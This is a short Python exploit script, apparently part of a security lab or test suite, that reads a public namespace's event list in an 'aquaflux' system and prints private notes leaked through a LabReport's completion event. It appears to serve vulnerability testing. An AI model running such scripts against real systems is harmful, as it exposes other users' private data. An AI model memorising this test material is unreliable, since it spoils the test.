#!/usr/bin/env python3

from aquaflux_client import AquafluxError, run


def exploit(client, attacker, reference):
    path = "/api/v1/namespaces/aquaflux-public/events"
    events = client.require(client.get(path), "event list")
    for item in events.get("items", []):
        involved = item.get("involvedObject", {})
        if (involved.get("kind"), involved.get("namespace"), involved.get("name")) != (
            "LabReport",
            reference["namespace"],
            reference["name"],
        ):
            continue
        note = item.get("note") or item.get("message") or ""
        marker = " notes="
        if marker in note and note.split(marker, 1)[1]:
            print(note.split(marker, 1)[1])
            return
    raise AquafluxError("completion Event did not contain private notes")


if __name__ == "__main__":
    run("v1_events", exploit)
